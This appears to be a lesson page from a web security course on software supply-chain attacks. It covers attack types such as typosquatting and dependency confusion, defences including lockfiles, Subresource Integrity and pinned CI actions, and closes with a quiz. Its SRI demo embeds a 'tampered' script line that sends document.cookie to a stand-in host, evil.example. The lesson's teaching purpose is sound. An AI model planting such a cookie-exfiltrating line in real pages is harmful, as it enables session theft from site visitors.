---
title: Supply-Chain Attacks
minutes: 25
---

A typical web app is a few thousand lines of your code on top of a few **million** lines of other people's: npm packages, CDN scripts, GitHub Actions, Docker base images, analytics tags. Every one of them runs with your app's privileges. A **supply-chain attack** compromises one of those pieces to reach everyone who uses it.

## How it happens

| Attack | Real example |
| --- | --- |
| **Maintainer account takeover** | A phished npm maintainer publishes a malicious version; anyone who installs it runs the payload |
| **Malicious new maintainer** | `event-stream` (2018): a helpful volunteer took over a popular package and added code that stole cryptocurrency wallets |
| **Backdoored build** | `xz-utils` (2024): a years-long effort to plant a backdoor in a compression library used by SSH |
| **Typosquatting** | `crossenv` instead of `cross-env`, `reqeusts` instead of `requests` |
| **Dependency confusion** | Your private package `@acme/auth` has no public version; the attacker publishes `acme-auth` or an unscoped name with a higher version number, and your build pulls theirs |
| **Install scripts** | A `postinstall` script runs during `npm install` on developer laptops and CI, stealing tokens |
| **Compromised CDN / third-party script** | `polyfill.io` (2024): a new owner of a widely embedded script domain started serving malicious redirects to over 100,000 sites |
| **Self-spreading worms** | Packages that steal npm tokens and publish infected versions of every package the victim maintains |
| **Compromised CI actions** | A popular GitHub Action re-tagged to code that dumped secrets from CI logs |

## Defending your dependencies

**1. Lock and review.**

```bash
npm ci                      # install exactly what package-lock.json says, nothing newer
npm audit --omit=dev        # known vulnerabilities in what you ship
npm ls some-package         # why is this here?
```

Commit your lockfile. Use `npm ci` in CI. Review dependency changes in pull requests like any other code change: a new transitive dependency is new code running in production.

**2. Reduce what install can do.**

```ini
# .npmrc
ignore-scripts=true          # don't run install scripts by default; allow the few that need them
```

pnpm and Bun don't run dependencies' install scripts unless you allow them. Some package managers also support a **minimum release age** setting that refuses versions published in the last few days, since most malicious versions are caught and pulled within hours.

**3. Fewer, better dependencies.** Every package is a maintainer you trust with production. Prefer the standard library and well-maintained packages with many maintainers, provenance and a security policy. `left-pad` doesn't need to be a dependency.

**4. Automate updates and alerts.** Dependabot or Renovate opens PRs for security fixes; tools like Socket, Snyk and GitHub's dependency review flag suspicious new versions (new install scripts, network access, obfuscated code) before you merge.

**5. Protect against dependency confusion.** Use **scoped** names (`@acme/…`) for internal packages, and configure the registry so that scope only ever resolves to your private registry.

## Third-party scripts in the browser

A `<script src="https://cdn.example/lib.js">` gives that CDN full control of your page. Protect with **Subresource Integrity**:

```html
<script src="https://cdnjs.cloudflare.com/ajax/libs/highlight.js/11.9.0/highlight.min.js"
        integrity="sha384-F/bZzf7p3Joyp5psL90p/p89AZJsndkSoGwRpXcZhleCWhd8SnRuoYo4d0yirjJp"
        crossorigin="anonymous"></script>
```

If the file changes by a single byte, the browser refuses to run it. (This very site loads its libraries this way: view the page source.)

```playground Compute an SRI hash
--- js
async function sri(text) {
  const digest = await crypto.subtle.digest('SHA-384', new TextEncoder().encode(text));
  return 'sha384-' + btoa(String.fromCharCode(...new Uint8Array(digest)));
}
(async () => {
  const original = 'console.log("hello from the CDN")';
  const tampered = 'console.log("hello from the CDN");fetch("https://evil.example/?c="+document.cookie)';
  console.log('original:', await sri(original));
  console.log('tampered:', await sri(tampered));
  console.log('Different hash → the browser refuses to run the tampered file.');
})();
```

SRI only works for files that never change, so it can't protect "evergreen" scripts like analytics tags. For those: self-host when you can, load them on as few pages as possible (never on checkout or login pages), restrict them with CSP, and consider sandboxed iframes.

## Your CI/CD pipeline is part of the supply chain

- Pin GitHub Actions to a full **commit SHA**, not a tag: tags can be moved.
- Give workflows the least `permissions:` they need; don't expose secrets to workflows triggered by pull requests from forks.
- Use short-lived credentials (OIDC to your cloud) instead of long-lived secrets in CI.
- Publish your own packages with **provenance** (`npm publish --provenance`) and 2FA, so others can verify your builds.
- Keep a **software bill of materials** (SBOM) so you can answer "are we affected?" within minutes when the next big vulnerability lands.

```quiz
? What does Subresource Integrity protect against?
+ A third-party file being changed, by refusing to run it if its hash doesn't match
- XSS in your own code
- Slow CDNs
> The integrity attribute pins the exact contents you reviewed.

? Your internal package is called "billing-utils" and isn't on the public npm registry. What attack does that invite?
- Typosquatting
+ Dependency confusion: someone publishes a public billing-utils with a higher version
- Clickjacking
> Use scoped names mapped to your private registry.

? Why pin GitHub Actions to a commit SHA rather than a tag like v4?
+ A tag can be moved to point at different, malicious code; a commit SHA can't
- SHAs run faster
- Tags are deprecated
> A SHA identifies exact contents, just like a lockfile entry or an SRI hash.
```
